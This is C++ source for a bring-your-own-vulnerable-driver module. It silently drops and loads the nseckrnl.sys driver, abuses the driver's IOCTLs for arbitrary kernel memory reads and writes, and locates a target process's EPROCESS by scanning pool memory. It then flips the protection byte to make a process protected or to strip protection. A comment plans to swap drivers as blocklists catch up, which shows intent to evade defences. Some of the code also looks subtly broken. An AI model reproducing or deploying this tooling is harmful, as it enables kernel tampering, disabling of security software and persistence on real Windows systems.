#include "byovd.h"
#include <winternl.h>
#include <vector>
#include <cstring>

typedef NTSTATUS(NTAPI* tNtLoadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* tNtUnloadDriver)(PUNICODE_STRING);

static tNtLoadDriver   pLoad;
static tNtUnloadDriver pUnload;
static HANDLE g_dev = INVALID_HANDLE_VALUE;
const ByovdDrv* g_byovd = nullptr;

// add more drivers here as the blocklist moves
static const ByovdDrv kDrivers[] = {
    { L"nseckrnl.sys", L"NSecKrnl", L"\\\\.\\NSecKrnl", 0x222040, 0x222044 },
};

struct RW { ULONGLONG addr; ULONGLONG buf; ULONG size; ULONG pad; };

typedef struct { ULONGLONG VA; SIZE_T Size; ULONG Tag; ULONG Pad; } POOL_ENT;
typedef struct { SIZE_T Count; POOL_ENT Entries[1]; } POOL_INFO;

static void EnablePriv() {
    HANDLE t; TOKEN_PRIVILEGES tp{};
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &t)) return;
    tp.PrivilegeCount = 1;
    LookupPrivilegeValueW(nullptr, SE_LOAD_DRIVER_NAME, &tp.Privileges[0].Luid);
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(t, FALSE, &tp, 0, nullptr, nullptr);
    CloseHandle(t);
}

static void RegWrite(const std::wstring& svc, const std::wstring& img) {
    HKEY h; DWORD v;
    std::wstring k = L"SYSTEM\\CurrentControlSet\\Services\\" + svc;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, k.c_str(), 0, nullptr, 0,
                        KEY_SET_VALUE, nullptr, &h, nullptr) != ERROR_SUCCESS) return;
    RegSetValueExW(h, L"ImagePath", 0, REG_EXPAND_SZ, (BYTE*)img.c_str(), (DWORD)((img.size() + 1) * 2));
    v = 1; RegSetValueExW(h, L"Type",         0, REG_DWORD, (BYTE*)&v, 4);
    v = 3; RegSetValueExW(h, L"Start",        0, REG_DWORD, (BYTE*)&v, 4);
    v = 1; RegSetValueExW(h, L"ErrorControl", 0, REG_DWORD, (BYTE*)&v, 4);
    RegCloseKey(h);
}

bool ByovdLoad(const std::wstring& dir) {
    pLoad   = (tNtLoadDriver)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtLoadDriver");
    pUnload = (tNtUnloadDriver)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtUnloadDriver");
    if (!pLoad || !pUnload) return false;
    EnablePriv();

    for (const auto& d : kDrivers) {
        std::wstring src = dir + L"\\" + d.file;
        if (GetFileAttributesW(src.c_str()) == INVALID_FILE_ATTRIBUTES) continue;

        std::wstring dst = dir + L"\\" + d.svc + L".sys";
        CopyFileW(src.c_str(), dst.c_str(), FALSE);
        SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

        RegWrite(d.svc, L"\\??\\" + dst);

        std::wstring reg = L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\" + std::wstring(d.svc);
        UNICODE_STRING us;
        us.Buffer = (PWSTR)reg.c_str();
        us.Length = us.MaximumLength = (USHORT)(reg.size() * 2);
        pLoad(&us);

        g_dev = CreateFileW(d.device, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                            OPEN_EXISTING, 0, nullptr);
        if (g_dev != INVALID_HANDLE_VALUE) { g_byovd = &d; return true; }
    }
    return false;
}

void ByovdUnload() {
    if (g_dev != INVALID_HANDLE_VALUE) { CloseHandle(g_dev); g_dev = INVALID_HANDLE_VALUE; }
    if (!g_byovd || !pUnload) return;
    std::wstring reg = L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\" + std::wstring(g_byovd->svc);
    UNICODE_STRING us;
    us.Buffer = (PWSTR)reg.c_str();
    us.Length = us.MaximumLength = (USHORT)(reg.size() * 2);
    pUnload(&us);
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, (L"SYSTEM\\CurrentControlSet\\Services\\" + std::wstring(g_byovd->svc)).c_str());
    g_byovd = nullptr;
}

bool KRead(ULONGLONG addr, void* buf, DWORD len) {
    if (g_dev == INVALID_HANDLE_VALUE) return false;
    RW q{ addr, (ULONGLONG)buf, len, 0 }; DWORD b = 0;
    return DeviceIoControl(g_dev, g_byovd->ioctlRead, &q, sizeof(q), nullptr, 0, &b, nullptr) != 0;
}

bool KWrite(ULONGLONG addr, const void* buf, DWORD len) {
    if (g_dev == INVALID_HANDLE_VALUE) return false;
    RW q{ addr, (ULONGLONG)buf, len, 0 }; DWORD b = 0;
    return DeviceIoControl(g_dev, g_byovd->ioctlWrite, &q, sizeof(q), nullptr, 0, &b, nullptr) != 0;
}

ULONGLONG KBase() {
    DWORD n = 0;
    typedef NTSTATUS(NTAPI* f)(ULONG, PVOID, ULONG, PULONG);
    auto p = (f)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!p) return 0;
    p(11, nullptr, 0, &n);
    std::vector<BYTE> b(n + 0x1000);
    if (p(11, b.data(), (ULONG)b.size(), &n) < 0) return 0;
    ULONGLONG cnt = *(ULONGLONG*)b.data();
    auto* e = (struct { ULONGLONG Base; ULONG Size; ULONG Flags; USHORT Idx; USHORT Pad; USHORT Len; USHORT Max; ULONGLONG Name; }*)(b.data() + 8);
    for (ULONGLONG i = 0; i < cnt && i < 8; i++) {
        wchar_t* nm = (wchar_t*)e[i].Name;
        if (nm && wcsstr(nm, L"ntoskrnl")) return e[i].Base;
    }
    return 0;
}

// Walk the 'Proc' pool tag, match pid, then brute the Protection byte
// and confirm each candidate by reading it back through the OS.
static ULONGLONG FindEprocess(DWORD pid, const wchar_t* image) {
    DWORD n = 0;
    typedef NTSTATUS(NTAPI* f)(ULONG, PVOID, ULONG, PULONG);
    auto p = (f)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!p) return 0;
    p(0x42, nullptr, 0, &n);
    std::vector<BYTE> b(n + 0x10000);
    if (p(0x42, b.data(), (ULONG)b.size(), &n) < 0) return 0;

    auto* pi = (POOL_INFO)b.data();
    char want[16] = { 0 };
    for (int i = 0; i < 15 && image[i]; i++) want[i] = (char)tolower((unsigned char)image[i]);

    for (SIZE_T i = 0; i < pi->Count; i++) {
        auto& e = pi->Entries[i];
        if (e.Tag != 'Proc' || e.Size < 0x400 || e.Size > 0x4000) continue;
        std::vector<BYTE> blk(e.Size);
        if (!KRead(e.VA, blk.data(), (DWORD)e.Size)) continue;

        bool nameOk = false;
        for (SIZE_T j = 0; j + 15 < blk.size(); j++) {
            char c[16] = { 0 };
            for (int k = 0; k < 15; k++) c[k] = (char)tolower(blk[j + k]);
            if (!memcmp(c, want, strlen(want))) { nameOk = true; break; }
        }
        if (!nameOk) continue;

        for (SIZE_T j = 0; j + 8 < blk.size(); j++)
            if (*(DWORD*)(blk.data() + j) == pid) return e.VA;
    }
    return 0;
}

bool KProtectPid(DWORD pid, const wchar_t* image) {
    ULONGLONG ep = FindEprocess(pid, image);
    if (!ep) return false;
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h) return false;

    for (DWORD off = 0x180; off < 0x340; off++) {
        BYTE cur = 0xFF;
        if (!KRead(ep + off, &cur, 1)) continue;
        if (cur != 0x00) continue;

        BYTE want = 0x52;                       // PsProtectedSignerWinTcb | Full
        if (!KWrite(ep + off, &want, 1)) continue;

        PS_PROTECTION pp{};
        bool ok = GetProcessInformation(h, ProcessProtectionInformation, &pp, sizeof(pp)) &&
                  pp.Type == PsProtectedTypeProtected && pp.Signer == 5;
        if (ok) { CloseHandle(h); return true; }

        BYTE zero = 0; KWrite(ep + off, &zero, 1);
    }
    CloseHandle(h);
    return false;
}

bool KUnprotectPid(DWORD pid, const wchar_t* image) {
    ULONGLONG ep = FindEprocess(pid, image);
    if (!ep) return false;
    for (DWORD off = 0x180; off < 0x340; off++) {
        BYTE cur = 0xFF;
        if (!KRead(ep + off, &cur, 1)) continue;
        if (cur == 0x52) { BYTE z = 0; return KWrite(ep + off, &z, 1); }
    }
    return false;
}